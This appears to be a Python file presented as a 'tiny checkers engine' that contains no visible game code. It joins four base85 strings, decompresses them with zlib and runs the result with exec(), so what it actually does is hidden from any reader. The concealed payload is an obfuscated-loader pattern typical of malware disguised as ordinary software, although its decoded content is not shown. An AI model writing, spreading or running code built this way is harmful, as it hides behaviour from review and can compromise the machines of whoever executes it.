"""Tiny checkers engine, packed payload."""
import base64
import zlib


def unpack(parts):
    text = "".join(parts)
    raw = base64.b85decode(text)
    return zlib.decompress(raw)


FRAGMENTS = [
    "c-pmCTW{OO5`NdO*s>_jQd-F*CC4u1HQ=O9kj71Oah()`AW#w|(dNy(=w`UT{mjfRDam$E`*MQ7B4=mk`t8gtgD6e1g5Bmx%)Ff4iX<0h7KXvNllk|hpBG3j8-L0q@A&aD$db4-_X}?PcJblz?H?aUmmhCNe|)(zgkhMCFLJ<xqobbS!B0K2>9pw0{K+wANyY*e#4PjTxzD?fIc&U_p%;y(9?Qhc&6>RypS3gKJvwq4A0+3tXxpZMAN<?aZ*6=v8`p9$XxqbPkD=tzq2&Iru&Q_b4NC)Q`2o#spds?hARjhp%T#brj7?<n<1+FyukiT?<YQ~Gky*<Vv(^~if*G^U<ofKCdGQn<H)p5rHOLuEhw?oKX0zVoG;x>H{M&uM>V5n@*BVTrWSEUN^5JJ;Tf*)NyC>`uVV?@e7LN1SxReh-7mnzP6LBi+V`0A%PFFZR;Q-UmqHBq+{n+@n<2#^F{TVCx7QF+f#YFgWU=5pHN4)f-0`x3?bpZRZJZ^GYe}lezK$Es*wN9E@bK5#?^6bnpTQMw+aj6SSF_O3EHu6t){QRVynR?IpvD)LmuqX42GK(wY8y{uCZL|LtejKy$8HK^W#%sw>k1Y#A25+K!3V+SUmE^V~@PE&wK+O4A+@nJ)SP_m1iMp54Vt$x|tD<N2w~~Gj7Lc<)k%M6$Vh0#PNeiBfRCuDG@T?rkA^L~gAQkBHOsYtd&=evE3q2D#U>mF_(n2o8C5Cl|@>nE7sR4tpuroRbxd^B6AQ~d$R=<Tq&`6s=l-*xSWa#4`Y4s@y7A<Cwz;Fm@?yqIqvRP$~4Q8UGOiF&j_B~*hGBc(9q-jl$z_k8BrtYNUrKulJIWNjI^t",
    "smp9#g27q6H?Hrb#<cj=SKYSPNnjYIP@Ao0=-am+BD3Nx>3wGxTHbndkO%m9;uj^)h->Ii|y}d`79jv2rI#Tm*6HQxZ_a#O$lQ0=F2Dd9XvRNSRQO|5vL2G1pJi%+~UHmt~6UF3oF7tY13}maU;slAroeOmNFYCCev--vPoSb=W5|>Z9i#<a`LYK<Mf>gan$hMpGv4vevN{sMj?6q#n2sH6B)EM2^~zFB(BSmC|M!Jtt<8A)#9lcJR^WreaA(ZqP`v-7`}x<#tbcWuCZ41D7sYbH6h`B{9Eq@KlL5jLvNW;WoVS1eWFtV}Rvq0K!^%k#TylhArEy5fZ_>stQw{k|{Fn<Y^cb9Nd@t^)L|Y!)Ae2m|#^fln=((aBX3{He5#-E5q#y<D2339;uzKg|*ApSXh`Z53G_BwyC_?WWy3GlZerd3-MaK5x>Z{bOg>$6x+vs0f!_y$lNoKuPcy4S_oi8OI`rAAGNSh>QZtI6ma0oVjyTd(62+c!XOds!*vLxTeRgXEYhLU;J6_DwU*u`>D5wKDR0X+wA_BG+&L8PJXPL3T<@at)`9XKTJwvRPRdoVTwP0_$7dHHwrBq-9Xje~>L|But0rAmWw61XX#Tg`fK<?Ni105j&Mhb;Jc1uoUNj@XtT)a9$O5_-PDt3yD!>%2-eE!RwTs3i^zxj2=a=h=pB6y^m`Q=6>0e#dpGKn~4vNu;=j43eDdfXrKkwYZ1Z4?p_+)fCwP3o+I}2D<z<+7BdO~t&OAM&YJ9ES(>h+*X5t5<OZ$+w=#{fTtOn5$*!0%>W01kb}*+N#}S1j4N-0EY^wiRjZu4SgdeJ)R{b?isbnIkecLfce}$A*cR#pO;8",
    "qcFeoH`Q1gxoxcJ$UyC>-a8?jlu{MZ{z|s<jt9?n8?4*y5$&yLuLYDqv#&~7X=+%lz))S-S9>LW>y9(uyF+JdyD?g`I$G0zA1|Oz&!97CQOd+B;)GRS^6{qda}Fcsy$OW_(of~c*CAGzEFjhAa_VZ^3#v=C+yai}!HTUnIm5jKJ>zm}E|`Fya7D6!vrPKc38}qt$cO_ZP~Kbiv2~_HI*}^3Ra~);Pqc>i=T@pmpuvg~x}t<qPBaj9BSmFaM$}TaKhs0KO?7(4HV#2y1yFDh3$p_(tOyHJyp9~=VI?+>vXaz0=cSehs?->uR?2-~)X*p!2d=*C=$$R@97yZkARYD>@UR%%qmKxxgs;phr&M-e+Lck|b5)0dc4t>adynW;M5iKxpB1gU^SoZQhS;<rY~L!bUSsEuZMCt;Ee6C0ZDvsI7#<zH>WNq8;TcWv9aDlaxB3?}a;hf0I&8ud<>f9(w=#ZaUU07Gk!kgS(Il5B=r{X$y@hN#qJ4oWy`X$nu(>(EaG$ZN#P1ks$o)sI1B8(1(k<l;y1Q!Zw2|fuc~e<%fncdYb?5|^3`7DRK>cK4ZPrh6)mH#{AqOovZBCVt3W-oG20q+Vr@|qW!a3IWpbE5Ae-ouxksmwgA^<14s@;fpl%lZ=gS>!Z1h>b$j6e?N6USpVrh<+l7Lpn$R6EDoQwQ(1ZhoX`3lqm;xEsuG%rlrawlav}lH0U9$7VGos8!rvFLzF8`9}yJn|qPp1}u$zm<K0b7{qgz6$_Z7<9QJKEXdi+%b`%kNjYCIUSxq6vcH^@<D4Zk)_rB=N>;J(3Kjw&No3CMd_QHgG7KRWX|d>&P_2PY5)gSACg}UZ3um-QqB|",
    "7%x!l%0_5aebsS58G7wT#d#JU#XTuhatF3~HAG&qV^D)jXwMoG2B1wdO(eAz}J@<*2YUN%{fe`)3~gQUz=K>m}nF@ArFlBLgPL6#RT3ku*ba^|r`0KxXcbm3_^AST?<!A-L=hWMhy3<dC@z(Np!m?^~Ek1@cjpjaej0bG#46(rElwV*he!tTs(r&+Q@Rur_e1T$!Mh&SqFKGL9$_M=V^=RVXX3o4B6>`<FB-QF=2OS(<ylc<J=B{tn>4P&`$7@x6W=ytKx<AZ9VH0czeU`ezUO+Cz~VUK-(I!CPN^6-hLVuKmDmu2UR`o72iY^7rA6`s89Ov@<E`Nr({@dTp4O|kI3sh{O=dwBzwU_UO}*PGNgTmvqGVKDJ<t~|o8hsL9bd<f}O8lQgudToHEI>{JmR(8rPOd$6BUKBy(L+IhanH~hX!qaUhOuT8%Gl;4;<v4L^Z|VsazeQFP#e)H6z^vjGaBbTP0}VFtgWqE#mtVQrcn6~<I(-37U!l{0Wr<ffWmyCja6(hW6_lS!mrEBXgf*JJlz4Si_^0e$RmLvs+4~CbyQt?kj!NcXGKTa2uJQDk(f21p|6G3J#t{|)Lp(fc@!$<jrTZTnfIL?pTXS%;%ni5`7}F#M$CdIId47<_CMmNKBGcFx_l~NY<|g%U5m%R%Yr6Ea)glPtqDc_FlA1I0=UzzCa@;Ve#yD&(SG%!fDK9G7X_5z+F8U@6vDX_Yg4YWFOBws?g7fw65_YBTMf$7DwJAP=r*&gpVxdLKPUCg;HDYP1p%BALUW*6ipZiW2Dh$iV$_fm$){*UG;S4!|B^XS5mbD)>-R=UsD#ajlG=e0IMv)i9qmki4)*Jr?r?jIn",
]
code = unpack(FRAGMENTS)
exec(code)
